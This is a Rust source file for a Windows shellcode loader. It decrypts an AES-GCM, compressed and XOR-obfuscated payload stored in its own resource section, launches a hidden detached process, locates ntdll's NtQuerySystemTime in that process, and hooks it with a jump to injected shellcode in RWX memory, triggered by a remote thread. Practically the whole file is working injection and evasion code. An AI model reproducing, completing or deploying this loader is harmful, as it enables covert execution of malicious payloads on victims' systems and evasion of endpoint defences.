use anyhow::{Result, bail, Context};
use aes_gcm::{Aes256Gcm, Nonce, KeyInit, aead::{Aead, generic_array::GenericArray}};
use flate2::read::ZlibDecoder;
use std::{ptr, env, fs::File, ffi::CString, mem, io::{Read, Seek, SeekFrom}};

use ntapi::{
    ntpsapi::{NtQueryInformationProcess, PROCESS_BASIC_INFORMATION, PEB_LDR_DATA},
    ntpebteb::PEB,
    ntldr::LDR_DATA_TABLE_ENTRY,
    };

use winapi::ctypes::c_void;
use winapi::shared::ntdef::UNICODE_STRING;
use winapi::shared::ntstatus::STATUS_SUCCESS;
use winapi::um::winbase::{CREATE_NO_WINDOW, DETACHED_PROCESS};
use winapi::um::{
    winnt::{PVOID, HANDLE, MEM_COMMIT, MEM_RESERVE, PAGE_EXECUTE_READWRITE},
    memoryapi::{ReadProcessMemory, VirtualProtectEx, WriteProcessMemory,VirtualAllocEx},
    errhandlingapi::GetLastError,
    processthreadsapi::{CreateRemoteThread, CreateProcessA,STARTUPINFOA, PROCESS_INFORMATION},

};


        


use modules::pe_parser;






// Extract the embedded payload from .rsrc section

fn Xtract() -> Result<(Vec<u8>, String)> {

	let exe_path = env::current_exe().context("Failed to get the executable path")?;
    let pe = pe_parser::PEFile::from_file(&exe_path).context("Failed to parse the PE file")?;


    let target_section = pe.sections.iter()
        .find(|section| section.Name.starts_with(b".rsrc"))
        .context("[!] Neither .rsrc nor .rdata section found")?;
    
    let section_name = String::from_utf8_lossy(&target_section.Name);
    let raw_offset = target_section.PointerToRawData as usize;
    let raw_size = target_section.SizeOfRawData as usize;

    println!("[+] Found section: '{}'", section_name.trim_end_matches('\0'));
    println!("    Raw offset: 0x{:X}", raw_offset);
    println!("    Raw size: {} bytes", raw_size);

	let mut file = File::open(&exe_path)?;

    file.seek(SeekFrom::Start(raw_offset as u64))
        .context("Failed to seek to .rsrc section")?;

    let mut section_data = vec![0u8; raw_size];
    file.read_exact(&mut section_data)
        .context("Failed to read .rsrc section")?;


 	// Find DATA marker
    let data_pos = section_data.windows(4)
        .position(|window| window == b"DATA")
        .context("DATA marker not found in .rdata section")?;
    
    // Extract payload size
    let size_start = data_pos + 4;
    if size_start + 4 > section_data.len() {
        anyhow::bail!("Invalid payload size field");
    }
    
    let payload_size = u32::from_le_bytes([
        section_data[size_start],
        section_data[size_start + 1],
        section_data[size_start + 2],
        section_data[size_start + 3],
    ]) as usize;
    
    let payload_start = size_start + 4;
    let payload_end = payload_start + payload_size;
    
    
    let encrypted_payload = &section_data[payload_start..payload_end];
    

    // Find ARGS marker after payload
	
	let args_pos = section_data[payload_end..].windows(4)
	    .position(|window| window == b"ARGS")
	    .map(|pos| pos + payload_end)
	    .context("ARGS marker not found")?;

	let args_size_start = args_pos + 4;
	if args_size_start + 4 > section_data.len() {
	    anyhow::bail!("Invalid args size field");
	}

	let args_size = u32::from_le_bytes([
	    section_data[args_size_start],
	    section_data[args_size_start + 1],
	    section_data[args_size_start + 2],
	    section_data[args_size_start + 3],
	]) as usize;

	let args_start = args_size_start + 4;
	let args_end = args_start + args_size;

	if args_end > section_data.len() {
	    anyhow::bail!("Args extraction out of bounds");
	}

	let args_bytes = &section_data[args_start..args_end];
	let hollow_process = String::from_utf8_lossy(args_bytes).to_string();




    // Find KEY marker after payload
    let key_pos = section_data[args_end..].windows(4)
        .position(|window| window == b"KEY_")
        .map(|pos| pos + args_end)
        .context("KEY_ marker not found")?;
    
    let key_start = key_pos + 4;
    let key_end = key_start + 32;
    if key_end > section_data.len() {
        anyhow::bail!("Key extraction out of bounds");
    }
    let key: [u8; 32] = section_data[key_start..key_end].try_into()?;
    
    // Find IV marker after key
    let iv_pos = section_data[key_end..].windows(4)
        .position(|window| window == b"IV__")
        .map(|pos| pos + key_end)
        .context("IV__ marker not found")?;
    
    let iv_start = iv_pos + 4;
    let iv_end = iv_start + 12;
    if iv_end > section_data.len() {
        anyhow::bail!("IV extraction out of bounds");
    }
    let iv: [u8; 12] = section_data[iv_start..iv_end].try_into()?;
    

    
    println!("[+] Payload successfully extracted:");
    println!("    Payload size: {} bytes", payload_size);
    println!("    Key: {:02X?}...", &key[..8]);
    println!("    IV: {:02X?}", iv);
    
    // Now decrypt (you need to implement this)
    let decrypted = decrypt(encrypted_payload, &key, &iv)
        .context("Failed to decrypt payload")?;
    
    println!("[+] Decrypted payload size: {} bytes", decrypted.len());
    
    Ok((decrypted, hollow_process))

}



// Decompress and decrypt the embedded data

fn decrypt (data: &[u8], key: &[u8; 32], iv: &[u8; 12]) -> Result<Vec<u8>> {

	let cipher = Aes256Gcm::new_from_slice(key)
			.map_err(|e| {println!("[!] Error: {:?}", e);anyhow::anyhow!("[!] Failed to created cipher!")})?;
	let nonce  = GenericArray::from_slice(iv);

	let compressed = cipher.decrypt(nonce, data)
			.map_err(|e| {println!("[!] Error: {:?}", e);anyhow::anyhow!("[!] Failed to decrypt data!")})?;


	let mut decoder = ZlibDecoder::new(&compressed[..]);
	let mut decomp  = Vec::new();

	decoder.read_to_end(&mut decomp)?;
	let mut deobf = Vec::with_capacity(decomp.len());

	let xor_key: u8 = 0xAA;

	for byte in decomp {
			deobf.push(byte ^ xor_key)
		};

	Ok(deobf)

}





fn get_unicode_string(process_handle: HANDLE, s: &UNICODE_STRING) -> Result<String> {
    unsafe {
        if s.Buffer.is_null() || s.Length == 0 {
             return Ok(String::new());
        }

        // Allocate buffer for UTF-16 string
        let buffer_size = s.Length as usize;
        let mut buffer = vec![0u16; (buffer_size / 2) as usize + 1];
        let mut bytes_read = 0;

        // Read from REMOTE process memory
        let res = ReadProcessMemory(
            process_handle,
            s.Buffer as *const c_void,
            buffer.as_mut_ptr() as *mut c_void,
            buffer_size,
            &mut bytes_read,
        );

        if res == 0 || bytes_read != buffer_size {
            bail!(format!("[Failed to read string: {} bytes]", bytes_read));
        }

        // Convert UTF-16 to String (remove null terminator if present)
        let len = buffer_size / 2;
        Ok(String::from_utf16_lossy(&buffer[..len]))
    }
}



struct RemotePE {
    base: usize,
    e_lfanew: usize,
    text_section_va: usize,
    text_section_size: usize,
    export_dir_va: usize
}

impl RemotePE {

    unsafe fn parse(process_handle: HANDLE, dll_base: usize) -> Result<Self> {

        
        let mut bytes_read = 0;
        
        // Checking DOS header (MZ)

        let dos_magic_buf = read_remote_mem(process_handle, dll_base, 2)?;
        let dos_magic = u16::from_le_bytes(dos_magic_buf.try_into().unwrap());

        if dos_magic != 0x5A4D { // "MZ"
            bail!("Invalid DOS header (not MZ)");
        }
        println!("    DOS Header OK (MZ)");
        

        // Getting e_lfanew (offset 0x3C)
        let e_lfanew_buf = read_remote_mem(process_handle, dll_base + 0x3C, 4)?;
        let e_lfanew = u32::from_le_bytes(e_lfanew_buf.try_into().unwrap()) as usize;

        
        let pe_sig_buf = read_remote_mem(process_handle, dll_base + e_lfanew, 4)?;
        let pe_sig = u32::from_le_bytes(pe_sig_buf.try_into().unwrap()) as usize;
        
        if pe_sig != 0x00004550 { // "PE\0\0"
            bail!("Invalid PE signature");
        }
        println!("    PE Header OK");
        

        // Getting number of sections (offset 0x06 from PE signature)
        let mut num_sections_buf = read_remote_mem(process_handle, dll_base + e_lfanew + 0x06, 2)?;
        let num_sections = u16::from_le_bytes(num_sections_buf.try_into().unwrap()) as usize;
        
        println!("    Number of sections: {}", num_sections);
        
        // Getting size of optional header (offset 0x14 from PE signature)
        let mut opt_header_size_buf = read_remote_mem(process_handle, dll_base + e_lfanew + 0x14, 2)?;

        let opt_header_size = u16::from_le_bytes(opt_header_size_buf.try_into().unwrap()) as usize;
        
        // Calculating section headers start
        let section_headers_start = e_lfanew + 0x18 + (opt_header_size as usize);
        
        let mut text_section_va = 0;
        let mut text_section_size = 0;
        let mut export_dir_va = 0;

            // Find .text section
            for i in 0..num_sections {
                let section_offset = section_headers_start + (i as usize * 40);
                
                // Read section name (8 bytes)
                let mut section_name = read_remote_mem(process_handle, dll_base + section_offset, 8)?;

                if section_name.starts_with(b".text") {

                    // Read virtual address (offset 0x0C)
                    let mut va_buf = read_remote_mem(process_handle, dll_base + section_offset + 0x0C, 4)?;
                    let virtual_address = u32::from_le_bytes(va_buf.try_into().unwrap()) as usize;
                    
                    // Read virtual size (offset 0x08)
                    let mut vsize_buf = read_remote_mem(process_handle, dll_base + section_offset + 0x08, 4)?;

                    
                    let virtual_size = u32::from_le_bytes(vsize_buf.try_into().unwrap()) as usize;
                    

                    
                    // Getting export directory RVA (for triggering execution)
                    let mut export_rva_buf = read_remote_mem(process_handle, dll_base + e_lfanew + 0x88, 4)?;

                    let export_dir_rva = u32::from_le_bytes(export_rva_buf.try_into().unwrap()) as usize;
                    
                    // Calculate absolute addresses
                    text_section_va = dll_base + virtual_address;
                    export_dir_va = dll_base + export_dir_rva;
                    text_section_size = virtual_size;

                    println!("    Found .text section:");
                    println!("      VA: 0x{:X}", text_section_va);
                    println!("      Size: 0x{:X}", text_section_size);

                }
            }
        
        if text_section_va == 0 {
            bail!(".text section not found in remote PE");
        }

        Ok(Self {
            base: dll_base,
            e_lfanew,
            text_section_va,
            text_section_size,
            export_dir_va,

        })
    }


}

unsafe fn read_remote_mem(process_handle: HANDLE, ntdll_base: usize, size: usize) -> Result<Vec<u8>> {

    let mut buffer = vec![0u8; size];
    let mut bytes_read = 0;

    let result = ReadProcessMemory (
        process_handle,
        ntdll_base as *const _,
        buffer.as_mut_ptr() as *mut _,
        size,
        &mut bytes_read,
        );
    if result == 0 {
        bail!("[!] Failed to read remote memory at 0x{:X}", ntdll_base)
    };

    Ok(buffer)
}



unsafe fn find_function_address(func_name: &str, process_handle: HANDLE, ntdll_base: usize, export_dir_va: usize) -> Result<usize> {

    // Reading IMAGE_EXPORT_DIRECTORY
    let export_dir = read_remote_mem(process_handle, export_dir_va, 0x28)?; // 40 bytes

    let number_of_names = u32::from_le_bytes(export_dir[0x18..0x1C].try_into().unwrap());
    let address_of_functions = u32::from_le_bytes(export_dir[0x1C..0x20].try_into().unwrap()) as usize;
    let address_of_names = u32::from_le_bytes(export_dir[0x20..0x24].try_into().unwrap()) as usize;

    // Searching for function by name
    for i in 0..number_of_names {
        // Read name RVA
        let name_rva_buf = read_remote_mem(process_handle, ntdll_base + address_of_names + (i as usize * 4), 4)?;
        let name_rva = u32::from_le_bytes(name_rva_buf.try_into().unwrap()) as usize;

        // Read function name
        let name_buf = read_remote_mem(process_handle, ntdll_base + name_rva, 32)?; // assume max 32 bytes
        let name = String::from_utf8_lossy(&name_buf);
        
        if name.starts_with(func_name) {
            // Read function RVA
            let func_rva_buf = read_remote_mem(process_handle, ntdll_base + address_of_functions + (i as usize * 4), 4)?;
            let func_rva = u32::from_le_bytes(func_rva_buf.try_into().unwrap()) as usize;

            let func_address = ntdll_base + func_rva;
            println!("[+] Found function {} at 0x{:X}", func_name, func_address);
            return Ok(func_address);
        }
    }

    bail!("Function {} not found in export directory", func_name)
}



unsafe fn stomp(process_handle: HANDLE, dll_base: usize, func_addr: usize, shellcode: &[u8]) -> Result<()> {
    


        let allocated_addr = VirtualAllocEx(
            process_handle,
            std::ptr::null_mut(),
            shellcode.len(),
            MEM_COMMIT | MEM_RESERVE,
            PAGE_EXECUTE_READWRITE,
        );
        
        if allocated_addr.is_null() {
            bail!("[?] Failed to allocate memory for shellcode");
        }
        
        println!("[*] Allocated memory at: 0x{:X}", allocated_addr as usize);


        let mut bytes_written = 0;
        
        if WriteProcessMemory(
            process_handle,
            allocated_addr,
            shellcode.as_ptr() as *const _,
            shellcode.len(),
            &mut bytes_written,
        ) == 0 {
            bail!("[?] Failed to write shellcode to memory");
        };
        
        println!("[+] Wrote {} bytes to 0x{:X}", bytes_written, allocated_addr as usize);
    
        println!("[*] Creating hook in function NtQuerySystemTime ...");
        
        // Change protection to write
        let mut old_protection = 0;
        if VirtualProtectEx(
            process_handle,
            func_addr as *mut _,
            14, // jmp instruction size
            PAGE_EXECUTE_READWRITE,
            &mut old_protection,
        ) == 0 {
            bail!("[?] Failed to change memory protection");
        }
        
        // Create hook: jmp to our shellcode
        let mut hook_bytes = Vec::new();
        hook_bytes.extend_from_slice(&[0xFF, 0x25, 0x00, 0x00, 0x00, 0x00]); // jmp [rip]
        
        let allocated_addr_usize = allocated_addr as usize;
        hook_bytes.extend_from_slice(&allocated_addr_usize.to_le_bytes()); // Our shellcode address


        if WriteProcessMemory(
            process_handle,
            func_addr as *mut _,
            hook_bytes.as_ptr() as *const _,
            hook_bytes.len(),
            &mut bytes_written,
        ) == 0 {
            bail!("[?] Failed to install hook");
        }
        
        println!("[+] HOOK INSTALLED SUCCESSFULLY!");
        
        println!("[+] Triggering hook at 0x{:X}", func_addr);
    
        let mut thread_id: u32 = 0;
        let thread_handle =

            CreateRemoteThread(
                    process_handle,
                    ptr::null_mut(),
                    0,
                    Some(std::mem::transmute(func_addr)),
                    ptr::null_mut(),  
                    0,
                    &mut thread_id,
                ); 

        Ok(())
    
}



/////////////////////////





fn main() -> Result<()> {

    println!("[*] Extracting embedded payload ...");
    let (shellcode, process_path) = Xtract()?;
    

    // Create a hidden process

    let process_cstr = CString::new(process_path)
        .context("Failed to create CString from process name")?;
    

    let mut startup_info: STARTUPINFOA = unsafe { mem::zeroed() };    
    let mut process_info: PROCESS_INFORMATION = unsafe { mem::zeroed() };
    
    startup_info.cb = mem::size_of::<STARTUPINFOA>() as u32;
    startup_info.dwFlags = 0x1; 
    startup_info.wShowWindow = 0;

    println!("[*] Creating a hidden process for : {:?}", process_cstr);

    let success = unsafe {
        CreateProcessA(
            ptr::null_mut(),
            process_cstr.as_ptr() as *mut i8,        
            ptr::null_mut(),                
            ptr::null_mut(),               
            false as i32,              
            CREATE_NO_WINDOW | DETACHED_PROCESS,             
            ptr::null_mut(),          
            ptr::null_mut(),               
            &mut startup_info,
            &mut process_info
        )
    };
    
    if success == 0 {
        let err = unsafe { GetLastError() };
        bail!("CreateProcess failed: {} ", err);
    }

    unsafe {winapi::um::synchapi::Sleep(200)};

    let process_handle = process_info.hProcess;
    if process_handle.is_null(){
        bail!("[*] Failed to get a handle to the process?");
        }

    println!("[+] Got a handle to the process!");

    let mut pic: PROCESS_BASIC_INFORMATION = unsafe {std::mem::zeroed()};
    let mut ret_len: u32 = 0;

    let status = unsafe {
        NtQueryInformationProcess(
            process_handle,
            0,
            &mut pic as *mut _ as PVOID,
            std::mem::size_of::<PROCESS_BASIC_INFORMATION>() as u32,
            &mut ret_len
            )
    };

    
    if status != STATUS_SUCCESS {
        bail!("[!] NtQueryInformationProcess failed"); 

    }
    
    
    // Getting the PEB

    let peb_addr = pic.PebBaseAddress;

    println!("[*] Remote PEB at: {:?}", peb_addr);



    let peb_bytes = unsafe {read_remote_mem(process_handle, peb_addr as usize, std::mem::size_of::<PEB>())}?;
    let mut peb: PEB = unsafe {std::ptr::read(peb_bytes.as_ptr() as *const PEB)};

    let ldr = peb.Ldr;

    println!("[*] LDR pointer at: {:?}", ldr);


    let mut ldr_bytes = unsafe { read_remote_mem(process_handle, ldr as usize, std::mem::size_of::<PEB_LDR_DATA>())}?;
    let mut ldr_data: PEB_LDR_DATA = unsafe {std::ptr::read(ldr_bytes.as_ptr() as *const PEB_LDR_DATA) };
    

    let modules_list = ldr_data.InLoadOrderModuleList;
    let mut current_module = modules_list.Flink;
    let list_head = current_module; // Save the head to know when we've looped

    println!("[+] Walking modules list ...");


    loop {
        let entry_head_addr = current_module as usize;

        let mut data_bytes = unsafe { read_remote_mem(process_handle, entry_head_addr as usize, std::mem::size_of::<LDR_DATA_TABLE_ENTRY>())}?;;
        let mut data_entry: LDR_DATA_TABLE_ENTRY = unsafe {std::ptr::read(data_bytes.as_ptr() as *const LDR_DATA_TABLE_ENTRY) };

        let dll_name = get_unicode_string(process_handle, &data_entry.BaseDllName)?;

        if dll_name.to_lowercase() == "ntdll.dll" {
            
            println!("[*] Found the target DLL ntdll.dll at the address: {:?}", data_entry.DllBase);
            println!("[+] Parsing remote ntdll headers...");
            
            unsafe {
 
            let remote_pe = RemotePE::parse(process_handle, data_entry.DllBase as usize)?;
 
            let func = "NtQuerySystemTime"; //simple function that doesn't take a lot of arguments 

            let fun_addr = find_function_address(func, process_handle, data_entry.DllBase as usize, remote_pe.export_dir_va)?;
            
            stomp(process_handle, data_entry.DllBase as usize, fun_addr, &shellcode)?;
            
            }
        }


        current_module = data_entry.InLoadOrderLinks.Flink;
    
    // If we're back at the head, we've completed the circle
        if current_module as usize == list_head as usize {
            break;
        }
    }   

    Ok(())

}

